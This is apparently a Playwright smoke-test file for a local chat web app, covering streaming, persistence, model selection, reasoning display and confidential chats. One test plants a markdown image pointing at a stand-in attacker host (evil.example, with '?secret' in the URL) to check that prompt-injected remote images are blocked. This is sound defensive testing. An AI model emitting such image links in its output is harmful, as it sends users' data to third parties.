// Smoke tests — chat: streaming, persistence, model cascade,
// confidential chats, regenerate.
//
// Each test gets a fresh browser context (fresh IndexedDB), so each one
// starts from the onboarding gate. The stub endpoint is the app's only
// network peer.
import { test, expect, type ChildProcess, type Page } from '@playwright/test'
import { startStub, completeOnboarding, reloadSettled } from '../helpers/stub'
import { workerPort } from '../helpers/ports'

const PORT = workerPort(8765)

let stub: ChildProcess

test.beforeAll(async () => {
  stub = await startStub(PORT, { MANY_MODELS: '1' }) // a second chat model to switch to
})

test.afterAll(() => stub?.kill())

test('send a message, stream the answer, get a title, persist across reload', async ({ page }) => {
  await completeOnboarding(page, PORT)

  // Start a conversation and send.
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('composer-input').fill('Hello Clea, how are you?')
  await page.getByTestId('composer-input').press('Enter')

  // The streamed answer (stub echoes the question) must appear. Assert on
  // the question, not the "You said:" prefix — robust whether or not the
  // date mark (unit-tested in tests/date-marks.test.ts) rides along.
  const assistant = page.getByTestId('msg-assistant').last()
  await expect(assistant).toContainText('Hello Clea, how are you?"')

  // Title generated from question + answer (stub answers "Stub Title").
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
  await expect(page.getByTestId('conv-list')).toContainText('Stub Title')

  // Persisted: reload => conversation and messages come back.
  await reloadSettled(page)
  await expect(page.getByTestId('conv-list')).toContainText('Stub Title')
  await page.getByTestId('conv-list').getByText('Stub Title').click()
  await expect(page.getByTestId('msg-user')).toHaveCount(1)
  await expect(page.getByTestId('msg-assistant')).toContainText('Hello Clea, how are you?"')
})

// The composer grows with a multi-line draft and must collapse back
// when it is sent — it used to stay at max height for the whole session.
test('the composer collapses after a multi-line message is sent', async ({ page }) => {
  await completeOnboarding(page, PORT)
  const ta = page.getByTestId('composer-input')
  await ta.fill('line one\nline two\nline three')
  const grown = await ta.evaluate((el) => el.clientHeight)
  expect(grown).toBeGreaterThan(60)

  await page.getByTestId('send-btn').click()
  await expect(page.getByTestId('msg-assistant')).toContainText('You said:')
  const after = await ta.evaluate((el) => el.clientHeight)
  expect(after).toBeLessThan(60)
})

// Reopening settings is a settings screen, not the onboarding screen:
// a title, a close that leaves without saving (after asking, and
// the settings panel), and a model list that is already loaded
// instead of a free-text field.
test('reopening settings: title, loaded models, close without saving', async ({ page }) => {
  await completeOnboarding(page, PORT)

  await page.getByTestId('open-settings').click()
  const panel = page.getByTestId('settings')
  await expect(panel).toBeVisible()
  await expect(panel.getByRole('heading', { level: 2, name: 'Settings' })).toBeVisible()
  await page.getByTestId('settings-nav-model').click()
  await expect(page.getByTestId('settings-chat-model').getByTestId('choice-trigger')).toBeVisible()

  // Closing discards the form (after asking): nothing was written.
  await page.getByTestId('endpoint-url').fill('http://127.0.0.1:9999')
  await expect(page.getByTestId('save-settings')).toHaveText('Save')
  await page.getByTestId('close-settings').click()
  await page.getByTestId('modal').getByRole('button', { name: 'Discard' }).click()
  await expect(page.getByTestId('conv-list')).toBeVisible()

  // The endpoint is still the stub's.
  await page.getByTestId('open-settings').click()
  await page.getByTestId('settings-nav-model').click()
  await expect(page.getByTestId('endpoint-url')).toHaveValue(`http://127.0.0.1:${PORT}`)

  // A URL that does not answer: Save stays possible, checks it with the
  // key and keeps the previous address (settings, which replaces the
  // "warn without blocking" probe on blur).
  await page.getByTestId('endpoint-url').fill('http://127.0.0.1:9999')
  await expect(page.getByTestId('save-settings')).toBeEnabled()
  await page.getByTestId('save-settings').click()
  await expect(page.getByTestId('modal')).toContainText('This address does not work', { timeout: 15_000 })
  await page.getByTestId('modal').getByRole('button', { name: 'Got it' }).click()
  await expect(page.getByTestId('endpoint-url')).toHaveValue(`http://127.0.0.1:${PORT}`)
  await page.keyboard.press('Escape')
  await expect(page.getByTestId('conv-list')).toBeVisible()
})

test('regenerate replaces the last answer with a fresh one', async ({ page }) => {
  await completeOnboarding(page, PORT)

  await page.getByTestId('new-conversation').click()
  await page.getByTestId('composer-input').fill('Please tell me a fact')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('You said:')

  // Regenerate: the old answer is removed and a fresh one streamed —
  // the count must stay 1 (not 2), then settle back on the canned text.
  await page.getByTestId('regenerate').click()
  await expect(page.getByTestId('msg-assistant')).toHaveCount(1)
  await expect(page.getByTestId('msg-assistant')).toContainText('You said:')
})

test('changing the model in a conversation updates the project default', async ({ page }) => {
  await completeOnboarding(page, PORT)

  // Conversation 1: open the model dropdown and pick another chat model.
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('model-trigger').click()
  await page.getByTestId('model-option-stub-model-1').click()

  // Conversation 2: its default model must be the one just chosen
  // (shown by its friendly name from the API).
  await page.getByTestId('new-conversation').click()
  await expect(page.getByTestId('model-trigger')).toHaveText('stub-model-1')
})

test('model dropdown shows friendly names, ids and the current check', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('new-conversation').click()

  // The trigger shows the current model's friendly name.
  await expect(page.getByTestId('model-trigger')).toHaveText('Stub Chat')

  await page.getByTestId('model-trigger').click()
  const chat = page.getByTestId('model-option-stub-chat-model')
  await expect(chat).toBeVisible()
  // Friendly name on top, raw id underneath, check on the current one.
  await expect(chat).toContainText('Stub Chat')
  await expect(chat).toContainText('stub-chat-model')
  await expect(chat).toHaveAttribute('aria-checked', 'true')
  await expect(page.getByTestId('model-option-stub-model-1')).toHaveAttribute('aria-checked', 'false')
  // One model list: an embeddings model cannot answer,
  // so the chat does not offer it — the same rows as the settings.
  await expect(page.getByTestId('model-option-stub-embed-model')).toHaveCount(0)

  // Escape closes the menu.
  await page.keyboard.press('Escape')
  await expect(page.getByTestId('model-option-stub-chat-model')).toHaveCount(0)
})

test('the actions on the last answer do not need a hover', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('composer-input').fill('Hello')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('You said')

  // Hover-only controls are invisible on a touch screen, and faint ones
  // are invisible everywhere. No hover is moved here on purpose.
  //
  // The LAST answer's actions stay visible; on a hover device the user
  // message's actions show on hover or focus, as in the mockup — on a
  // touch screen they are always there (ui-chat-layout covers both).
  await expect(page.getByTestId('copy-message')).toHaveCSS('opacity', '1')
  await expect(page.getByTestId('regenerate')).toHaveCSS('opacity', '1')
  // …and the thread has room so the last row is not under the composer.
  await expect(page.getByTestId('messages')).toHaveCSS('padding-bottom', '60px')
})

// An empty sidebar says so, and a search that hits nothing says what
// was searched. It used to read "Search conversations" in both cases.
test('the sidebar empty state is not the search placeholder', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.locator('.find input').fill('zzzz-no-such-title')
  await expect(page.getByTestId('hist-empty')).toContainText('Nothing matches “zzzz-no-such-title”')
  await page.locator('.find input').fill('')

  // ≤4 projects: the row is the "new project" shortcut (v1 bars).
  await page.getByTestId('all-projects-btn').click()
  await page.getByTestId('modal-input').fill('Empty project')
  await page.getByTestId('modal-confirm').click()
  await expect(page.getByTestId('hist-empty')).toHaveText('No conversations yet.')
})

// Conversations are renamable, and the row menu does not need a hover.
test('a conversation can be renamed from the sidebar', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('composer-input').fill('Hello')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title')

  await expect(page.getByTestId('conv-menu')).toHaveCSS('visibility', 'visible')
  await page.getByTestId('conv-menu').click()
  await page.getByTestId('conv-rename').click()
  await page.getByTestId('modal-input').fill('Renamed by hand')
  await page.getByTestId('modal-confirm').click()

  await expect(page.getByTestId('conv-title')).toHaveText('Renamed by hand')
  await expect(page.getByTestId('conv-list')).toContainText('Renamed by hand')
  // The new title is the persisted one, not a UI-only echo.
  await reloadSettled(page)
  await page.getByTestId('conv-list').getByText('Renamed by hand').click()
  await expect(page.getByTestId('conv-title')).toHaveText('Renamed by hand')
})

// The ⋯ stays pinned to the row: a long title ellipsizes instead of shoving
// the menu icon out of the sidebar.
test('a long title truncates, the ⋯ stays inside the sidebar', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('composer-input').fill('Hello')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title')

  await page.getByTestId('conv-menu').click()
  await page.getByTestId('conv-rename').click()
  await page.getByTestId('modal-input').fill(
    'A very long conversation title that cannot be read in one line in the sidebar',
  )
  await page.getByTestId('modal-confirm').click()

  const icon = page.getByTestId('conv-menu')
  await expect(icon).toBeVisible()
  const inside = await icon.evaluate((el) => {
    const row = el.closest('.it')!.getBoundingClientRect()
    return el.getBoundingClientRect().right <= row.right + 1
  })
  expect(inside).toBe(true)
  // v1: the "…" is a sibling of the row button; the title is the .clip
  // span inside the .go button.
  expect(await icon.evaluate((el) =>
    getComputedStyle(el.closest('.it')!.querySelector('.go .clip')!).textOverflow)).toBe('ellipsis')
})

test('an image-only model is not offered in the chat picker', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('model-trigger').click()
  // The stub advertises stub-image-model with output_modalities: ["image"].
  await expect(page.getByTestId('model-option-stub-image-model')).toHaveCount(0)
  // …and the chat models are still there (no modality field = keep them).
  await expect(page.getByTestId('model-option-stub-chat-model')).toBeVisible()
})

test('the answer renders token by token while streaming', async ({ page }) => {
  // A dedicated SLOW stub (300ms between chunks, ~1.5s total) makes
  // partial text observable mid-stream. Regression guard: the store once
  // mutated the raw message object instead of the reactive one, so the
  // bubble stayed empty until the stream finished.
  const slowPort = workerPort(8790)
  const slowStub = await startStub(slowPort, { STREAM_DELAY_MS: '300' })
  try {
    await completeOnboarding(page, slowPort)
    await page.getByTestId('new-conversation').click()
    await page.getByTestId('composer-input').fill('Please stream this')
    await page.getByTestId('composer-input').press('Enter')

    const assistant = page.getByTestId('msg-assistant').last()
    // The first streamed chunk ("Hello!") must be on screen well before
    // the full answer exists (~1.5s later). If streaming rendering is
    // broken, nothing appears until the end and this times out.
    await expect(assistant).toContainText('Hello!', { timeout: 900 })
    // And it settles on the full canned reply (echoed question).
    await expect(assistant).toContainText('Please stream this"', { timeout: 5000 })
  } finally {
    slowStub.kill()
  }
})

test('app works without crypto.randomUUID (insecure contexts: phone over LAN http)', async ({ context, page }) => {
  // crypto.randomUUID only exists in secure contexts (https / localhost).
  // A phone reaching the app via http://<LAN-IP> has no randomUUID —
  // simulate that here so the regression cannot slip back in.
  await context.addInitScript(() => {
    try {
      delete crypto.randomUUID
    } catch {
      /* read-only binding: ignore */
    }
  })

  await completeOnboarding(page, PORT)
  // No click needed: the app opens directly on a fresh conversation.
  await page.getByTestId('composer-input').fill('Insecure context test')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('Insecure context test"')
  // Title generation also relies on ids all over the place.
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
})

test('the app opens directly on a new conversation (no home screen)', async ({ page }) => {
  await completeOnboarding(page, PORT)
  // Nothing to click: a conversation is already open with its composer.
  await expect(page.getByTestId('conv-title')).toBeVisible()
  await expect(page.getByTestId('composer-input')).toBeVisible()

  // After a reload too: a fresh conversation, previous ones still listed.
  await page.getByTestId('composer-input').fill('To be remembered')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
  await reloadSettled(page)
  await expect(page.getByTestId('conv-title')).toBeVisible()
  await expect(page.getByTestId('composer-input')).toBeVisible()
  await expect(page.getByTestId('conv-list')).toContainText('Stub Title')
})

test('reasoning: live indicator while thinking, hidden-by-default disclosure', async ({ page }) => {
  // A dedicated stub (REASONING=1, 100ms chunks) streams reasoning tokens
  // BEFORE the answer, so the "thinking" phase is observable.
  const port = workerPort(8791)
  const stub = await startStub(port, { REASONING: '1', STREAM_DELAY_MS: '100' })
  try {
    await completeOnboarding(page, port)
    await page.getByTestId('composer-input').fill('Think about it')
    await page.getByTestId('composer-input').press('Enter')

    // While the model thinks, the indicator is on screen.
    await expect(page.getByTestId('thinking-indicator')).toBeVisible()

    // The answer then streams in and the indicator goes away.
    const assistant = page.getByTestId('msg-assistant').last()
    await expect(assistant).toContainText('Think about it"', { timeout: 5000 })
    await expect(page.getByTestId('thinking-indicator')).toHaveCount(0)

    // The reasoning is HIDDEN by default; one flat toggle reveals it.
    const toggle = page.getByTestId('reasoning-toggle')
    await expect(toggle).toBeVisible()
    await expect(toggle).toHaveAttribute('aria-expanded', 'false')
    // The folded detail stays in the page, hidden, so an opened line keeps
    // its place and focus while text arrives.
    await expect(page.getByTestId('reasoning-text')).toBeHidden()
    await toggle.click()
    await expect(page.getByTestId('reasoning-text')).toContainText('Let me think about this carefully')
    await expect(toggle).toHaveAttribute('aria-expanded', 'true')

    // The reasoning is persisted with the message: after a reload the
    // toggle is back, collapsed again. (Wait for the title first: it is a
    // slow stream under STREAM_DELAY_MS=100, and reloading mid-flight
    // would drop it before it can be persisted.)
    await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
    await reloadSettled(page)
    await page.getByTestId('conv-list').getByText('Stub Title').click()
    await expect(toggle).toHaveAttribute('aria-expanded', 'false')
    await expect(page.getByTestId('reasoning-text')).toBeHidden()
    await toggle.click()
    await expect(page.getByTestId('reasoning-text')).toContainText('Let me think about this carefully')
  } finally {
    stub.kill()
  }
})

// The thinking is labelled with its duration and visually separated
// from the answer.
test('the reasoning is labelled with its duration and set apart', async ({ page }) => {
  const port = workerPort(8791)
  const stub = await startStub(port, { REASONING: '1', STREAM_DELAY_MS: '50' })
  try {
    await completeOnboarding(page, port)
    await page.getByTestId('composer-input').fill('Think')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant')).toContainText('You said')

    await expect(page.getByTestId('reasoning-toggle')).toContainText('Thought for')
    await page.getByTestId('reasoning-toggle').click()
    // The mockup's foldable line (.lnd) sets the detail
    // apart with a 1px --line-2 rule.
    await expect(page.getByTestId('reasoning-text')).toHaveCSS('border-left-width', '1px')
  } finally {
    stub.kill()
  }
})

// The reasoning is openable DURING the thinking phase, not only after
// the answer starts, and the live box is capped at 40% of the viewport.
test('the reasoning can be opened while the model is still thinking', async ({ page }) => {
  const port = workerPort(8792)
  const stub = await startStub(port, { REASONING: '1', STREAM_DELAY_MS: '200' })
  try {
    await completeOnboarding(page, port)
    await page.getByTestId('composer-input').fill('Think')
    await page.getByTestId('composer-input').press('Enter')

    await expect(page.getByTestId('thinking-indicator')).toBeVisible()
    const toggle = page.getByTestId('thinking-indicator')
    await expect(toggle).toContainText('Thinking')
    await toggle.click()
    const box = page.getByTestId('reasoning-text')
    await expect(box).toBeVisible()
    await expect(box).toContainText('Let me think')
    const [boxH, vh] = await page.evaluate(() => [
      document.querySelector('[data-testid="reasoning-text"]')!.getBoundingClientRect().height,
      window.innerHeight,
    ])
    expect(boxH).toBeLessThanOrEqual(vh * 0.4 + 2)

    // An OPEN box follows the stream — once the reasoning overflows
    // the 40vh cap, its bottom stays glued to the newest token. (The old
    // `ref="reasoningBox"` inside the v-for is an array in Vue 3, so it
    // never scrolled at all.)
    await expect.poll(async () => page.evaluate(() => {
      const el = document.querySelector('[data-testid="reasoning-text"]')
      return el.scrollHeight > el.clientHeight &&
        el.scrollHeight - el.scrollTop - el.clientHeight < 2
    }), { timeout: 15_000 }).toBe(true)
  } finally {
    stub.kill()
  }
})

test('the previous reasoning is sent back to the model on the next turn', async ({ page }) => {
  // With REASONING=1 the stub ECHOES any reasoning_content it receives
  // in the assistant history — asserting on that echo in the UI proves
  // the app re-sent the model's own reasoning.
  const port = workerPort(8793)
  const stub = await startStub(port, { REASONING: '1' })
  try {
    await completeOnboarding(page, port)

    // Turn 1: the model thinks and answers.
    await page.getByTestId('composer-input').fill('Think about it')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant').last()).toContainText('Think about it"', { timeout: 5000 })
    // No reasoning in the history yet: no echo.
    await expect(page.getByTestId('msg-assistant').last()).not.toContainText('echo of your reasoning')

    // Turn 2: the app must include turn 1's reasoning_content in the
    // request — the stub echoes it in its reply.
    await page.getByTestId('composer-input').fill('And now the sequel')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant').last())
      .toContainText('echo of your reasoning: "Let me think about this carefully', { timeout: 5000 })
  } finally {
    stub.kill()
  }
})

test('an empty conversation is not persisted until it has content', async ({ page }) => {
  const rows = (page: any) => page.locator('.hist .it')
  await completeOnboarding(page, PORT)
  // The app opens on an empty conversation: the menu is still empty.
  await expect(rows(page)).toHaveCount(0)

  // Clicking "new conversation" again changes nothing.
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('new-conversation').click()
  await expect(rows(page)).toHaveCount(0)

  // First message: the conversation enters the menu…
  await page.getByTestId('composer-input').fill('Hello there')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
  await expect(rows(page)).toHaveCount(1)

  // …and it survives a reload; the two empty ones are gone for good.
  await reloadSettled(page)
  await expect(rows(page)).toHaveCount(1)
  await expect(page.getByTestId('conv-list')).toContainText('Stub Title')
})

test('the sidebar has one toggle when open, and the topbar is the way back', async ({ page }) => {
  // Regression: the only toggle used to live INSIDE the sidebar — fold it
  // and the button slid away with it, with no way back on desktop.
  // The duplicate (sidebar button + topbar button, both visible at once)
  // is gone; the topbar button appears only when the sidebar is folded.
  await completeOnboarding(page, PORT)

  // Sidebar open: its own button is the toggle, the topbar one is hidden.
  await expect(page.getByTestId('collapse-sidebar')).toBeVisible()
  await expect(page.getByTestId('menu-btn')).toBeHidden()

  // …fold the sidebar: the app gets the collapsed class…
  await page.getByTestId('collapse-sidebar').click()
  await expect(page.locator('.app')).toHaveClass(/side-collapsed/)

  // …and the topbar button (now visible) brings it back.
  await expect(page.getByTestId('menu-btn')).toBeVisible()
  await page.getByTestId('menu-btn').click()
  await expect(page.locator('.app')).not.toHaveClass(/side-collapsed/)
})

test('confidential chats: listed with the mask, leave asks save/discard', async ({ page }) => {
  await completeOnboarding(page, PORT)

  await page.getByTestId('new-confidential').click()
  await expect(page.getByTestId('confidential-strip')).toBeVisible()
  await expect(page.getByTestId('conv-title')).toHaveText('Confidential')

  await page.getByTestId('composer-input').fill('A secret between us')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('A secret between us"')

  // Listed while active — with the domino mask…
  const rows = page.locator('.hist .it')
  await expect(rows).toHaveCount(1)
  await expect(page.locator('.hist .mask-ico')).toHaveCount(1)

  // …but leaving it asks: save / leave without saving / stay.
  await page.getByTestId('new-conversation').click()
  const dlg = page.getByTestId('leave-conf-dialog')
  await expect(dlg).toBeVisible()

  // "Stay": nothing changed, still listed with the mask.
  await page.getByTestId('modal-cancel').click()
  await expect(page.getByTestId('confidential-strip')).toBeVisible()
  await expect(page.locator('.hist .mask-ico')).toHaveCount(1)

  // Ask again and leave WITHOUT saving: dropped entirely…
  await page.getByTestId('new-conversation').click()
  await expect(dlg).toBeVisible()
  await page.getByTestId('modal-middle').click()
  await expect(page.getByTestId('confidential-strip')).toHaveCount(0)
  await expect(page.getByTestId('msg-user')).toHaveCount(0)
  await expect(rows).toHaveCount(0)

  // …and nothing was ever written to the database.
  await reloadSettled(page)
  await expect(rows).toHaveCount(0)
  await expect(page.getByTestId('conv-list')).not.toContainText('secret')
})

test('saving a confidential conversation makes it ordinary', async ({ page }) => {
  await completeOnboarding(page, PORT)

  await page.getByTestId('new-confidential').click()
  await page.getByTestId('composer-input').fill('Keep this one')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('Keep this one"')

  // Leave and choose save: it becomes a regular conversation of the
  // current project, titled from the first message, without the mask.
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('leave-conf-dialog').waitFor()
  await page.getByTestId('modal-confirm').click()
  const rows = page.locator('.hist .it')
  await expect(page.getByTestId('conv-list')).toContainText('Keep this one')
  await expect(rows).toHaveCount(1)
  await expect(page.locator('.hist .mask-ico')).toHaveCount(0)

  // …and it survives a reload (persisted now), with its messages.
  await reloadSettled(page)
  await expect(page.getByTestId('conv-list')).toContainText('Keep this one')
  await page.getByTestId('conv-list').getByText('Keep this one').click()
  await expect(page.getByTestId('msg-user')).toHaveCount(1)
})

test('a confidential conversation can be saved from the title menu', async ({ page }) => {
  await completeOnboarding(page, PORT)

  await page.getByTestId('new-confidential').click()
  await page.getByTestId('composer-input').fill('From the menu')
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('From the menu"')

  // Title menu → Save: the confirmation sheet, then the conversation is
  // ordinary (listed without the mask, toast, no leave dialog).
  await page.getByTestId('ctx').click()
  await page.getByTestId('ctx-save').click()
  await expect(page.getByTestId('save-conf-dialog')).toBeVisible()
  await page.getByTestId('modal-confirm').click()
  const rows = page.locator('.hist .it')
  await expect(page.getByTestId('conv-list')).toContainText('From the menu')
  await expect(rows).toHaveCount(1)
  await expect(page.locator('.hist .mask-ico')).toHaveCount(0)
  await expect(page.getByTestId('toast')).toBeVisible()
})

test('model output cannot load a remote image (P1-4)', async ({ page }) => {
  await completeOnboarding(page, PORT)
  await page.getByTestId('new-conversation').click()
  await page.getByTestId('composer-input').fill(
    '![evil](https://evil.example/track.png?secret) ' +
      '![inline](data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=)',
  )
  await page.getByTestId('composer-input').press('Enter')
  await expect(page.getByTestId('msg-assistant')).toContainText('You said:')

  // Poll: markdown is rendered as the stream lands.
  // A prompt-injected remote image is a read of the user's data by a
  // third party — it never reaches the network. The inline data URL
  // makes no request, so it stays.
  await expect.poll(async () =>
    page.locator('.markdown img').evaluateAll((els) =>
      els
        // The kit 04 paraphe is a local brand image inside a <p>, not
        // model output — only markdown images are under test here.
        .filter((e) => !e.closest('.clea-paraph'))
        .map((e) => e.getAttribute('src')?.slice(0, 5)),
    )
  , { timeout: 10_000 }).toEqual(['data:'])
})

test('the title comes from the conversation that produced it (P2-3)', async ({ page }) => {
  const slowPort = workerPort(8791)
  const slowStub = await startStub(slowPort, { STREAM_DELAY_MS: '300', TITLE_ECHO: '1' })
  try {
    await completeOnboarding(page, slowPort)
    await page.getByTestId('new-conversation').click()
    await page.getByTestId('composer-input').fill('Title me please')
    await page.getByTestId('composer-input').press('Enter')

    // Leave the conversation while its stream is still in flight: the
    // title call runs in the stream's `finally`, after the switch.
    await page.getByTestId('new-conversation').click()

    // Poll: the title lands when the stream finishes. With TITLE_ECHO the
    // stub titles a conversation with ITS question, so an unfixed build —
    // which titles from the EMPTY conversation the user switched to — can
    // never produce this string.
    await expect.poll(() => titlesInDb(page).then((t) => t.join('|')), { timeout: 10_000 })
      .toContain('Title me please')
  } finally {
    slowStub.kill()
  }
})

/** Titles as they sit in IndexedDB (raw IDB: the app's own store). */
async function titlesInDb(page: Page): Promise<string[]> {
  return page.evaluate(async () => {
    const db = await new Promise<IDBDatabase>((resolve, reject) => {
      const r = indexedDB.open('clea')
      r.onsuccess = () => resolve(r.result)
      r.onerror = () => reject(r.error)
    })
    try {
      const rows = await new Promise<Record<string, unknown>[]>((resolve, reject) => {
        const q = db.transaction('conversations', 'readonly').objectStore('conversations').getAll()
        q.onsuccess = () => resolve(q.result as Record<string, unknown>[])
        q.onerror = () => reject(q.error)
      })
      return rows.map((r) => String(r.title ?? ''))
    } finally {
      db.close()
    }
  })
}

test('a hung title call is aborted, the conversation is still titled', async ({ page }) => {
  const hangPort = workerPort(8794)
  const hangStub = await startStub(hangPort, { TITLE_HANG: '1' })
  try {
    await completeOnboarding(page, hangPort)
    await page.getByTestId('new-conversation').click()
    const question = 'Please explain in detail how the sync protocol negotiates snapshots'
    await page.getByTestId('composer-input').fill(question)
    await page.getByTestId('composer-input').press('Enter')
    // The chat answer arrives normally; the title call never answers. The
    // app's own 15s deadline aborts it and the fallback title (the truncated
    // question) is used — otherwise the conversation stays untitled forever.
    await expect(page.getByTestId('conv-title')).toHaveText(question.slice(0, 40) + '…', { timeout: 30_000 })
  } finally {
    hangStub.kill()
  }
})

test('the keyboard covers new chat, stop and edit-last', async ({ page }) => {
  const slowPort = workerPort(8797)
  const slowStub = await startStub(slowPort, { STREAM_DELAY_MS: '250' })
  try {
    await completeOnboarding(page, slowPort)

    // Ctrl/Cmd+Shift+O: a brand new conversation, cursor in the composer.
    await page.getByTestId('composer-input').fill('first question')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.locator('.msg.u').first()).toContainText('first question')

    await page.keyboard.press('Control+Shift+O')
    await expect(page.locator('.msg.u')).toHaveCount(0)
    await expect(page.getByTestId('composer-input')).toBeFocused()

    // Escape stops a stream in flight.
    await page.getByTestId('composer-input').fill('a long answer please')
    await page.getByTestId('composer-input').press('Enter')
    await page.waitForTimeout(400)
    await page.keyboard.press('Escape')
    await expect(page.getByTestId('stop-btn')).toBeHidden()

    // Arrow-up in an empty composer opens the editor on the last question.
    await page.getByTestId('new-conversation').click()
    await page.getByTestId('composer-input').fill('second question')
    await page.getByTestId('composer-input').press('Enter')
    // The reply must be finished: Arrow-up edits only when nothing streams.
    // The reply must be finished: Arrow-up edits only when nothing streams.
    await expect(page.locator('.msg.a.done')).toHaveCount(1, { timeout: 15000 })

    await page.getByTestId('composer-input').click()
    await page.keyboard.press('ArrowUp')
    await expect(page.getByTestId('edit-box')).toHaveValue('second question')
  } finally {
    slowStub.kill()
  }
})

test('the code block copy button says what it did', async ({ page }) => {
  const codePort = workerPort(8798)
  const codeStub = await startStub(codePort, { CODE_REPLY: '1' })
  try {
    await completeOnboarding(page, codePort)
    await page.getByTestId('composer-input').fill('give me code')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.locator('.msg.a.done')).toHaveCount(1, { timeout: 15000 })

    const btn = page.locator('[data-testid="copy-code"]')
    await expect(btn).toHaveAttribute('title', 'Copy code')
    await btn.click()
    await expect(btn).toHaveAttribute('title', 'Copied')
  } finally {
    codeStub.kill()
  }
})

test('a network failure names the endpoint, not "Failed to fetch"', async ({ page }) => {
  const deadPort = workerPort(8796)
  const stub = await startStub(deadPort)
  await completeOnboarding(page, deadPort)
  stub.kill() // the server is gone: the next request cannot connect

  await page.getByTestId('composer-input').fill('hello?')
  await page.getByTestId('composer-input').press('Enter')

  await expect(page.getByTestId('msg-error')).toContainText(`http://127.0.0.1:${deadPort}`, { timeout: 10_000 })
  await expect(page.getByTestId('msg-error')).toContainText('is the server running')
})

test('a failed request is an error block, not an answer', async ({ page }) => {
  const failPort = workerPort(8795)
  const failStub = await startStub(failPort, { FAIL_FIRST: '1' })
  try {
    await completeOnboarding(page, failPort)
    await page.getByTestId('composer-input').fill('trigger the failure')
    await page.getByTestId('composer-input').press('Enter')

    // A distinct block with Retry and Settings — the error text is NOT in
    // the assistant message.
    await expect(page.getByTestId('msg-error')).toContainText('server answered 500', { timeout: 10_000 })

    // Retry: the request runs again and this time the answer is real.
    await page.getByTestId('retry').click()
    await expect(page.getByTestId('msg-assistant').last())
      .toContainText('trigger the failure"', { timeout: 10_000 })
    await expect(page.getByTestId('msg-error')).toHaveCount(0)
    // The failed attempt already got the title ("Stub Title" is no sign
    // the retried answer was written): wait for the answer to end, or the
    // reload can abort it before its row is written.
    await expect(page.getByTestId('msg-assistant').last()).toHaveClass(/done/, { timeout: 10_000 })
    await expect(page.getByTestId('send-btn')).toBeVisible()

    // Nothing of the failure was persisted: after a reload the history is
    // the question and the real answer, no error text anywhere.
    await reloadSettled(page)
    await page.getByTestId('conv-list').getByText('Stub Title').click()
    await expect(page.getByTestId('msg-error')).toHaveCount(0)
    await expect(page.getByTestId('msg-user')).toHaveCount(1)
    await expect(page.getByTestId('msg-assistant')).toHaveCount(1)
    await expect(page.getByTestId('msg-assistant').last()).not.toContainText('500')
  } finally {
    failStub.kill()
  }
})

// A reply that FAILED after streaming partial text is persisted —
// so its partial text must stay in the model's history for the rest of
// the session (before the fix it vanished until a reload, and "continue"
// had nothing to continue from).
test('a failed reply with partial text stays in the history', async ({ page }) => {
  const port = workerPort(8799)
  const stub = await startStub(port, { FAIL_STREAMS: '1' })
  try {
    await completeOnboarding(page, port)
    await page.getByTestId('composer-input').fill('make me a long story')
    await page.getByTestId('composer-input').press('Enter')

    // The stream dies mid-way: partial text + an error block.
    await expect(page.getByTestId('msg-error')).toBeVisible({ timeout: 10_000 })
    await expect(page.getByTestId('msg-assistant').last()).toContainText('Hello!', { timeout: 10_000 })

    // Turn 2: the stub echoes the last assistant content of the request.
    // Without the fix the partial answer is filtered out of the history,
    // so the echo is absent — "continue" has nothing to continue from.
    await page.getByTestId('composer-input').fill('continue')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant').last())
      .toContainText('[previous: "Hello!', { timeout: 10_000 })
  } finally {
    stub.kill()
  }
})

// The other half: STOPPING a reply with partial text is not an
// error, and its partial text must still be in the next turn's history.
test('a reply stopped mid-stream keeps its partial text in the history', async ({ page }) => {
  const port = workerPort(8800)
  // Slow enough that the stop button is still there when we click it.
  const stub = await startStub(port, { STREAM_DELAY_MS: '700' })
  try {
    await completeOnboarding(page, port)
    await page.getByTestId('composer-input').fill('make me a long story')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant').last()).toContainText('Hello!', { timeout: 10_000 })
    await page.getByTestId('stop-btn').click()
    // A stopped reply with text is not an error block.
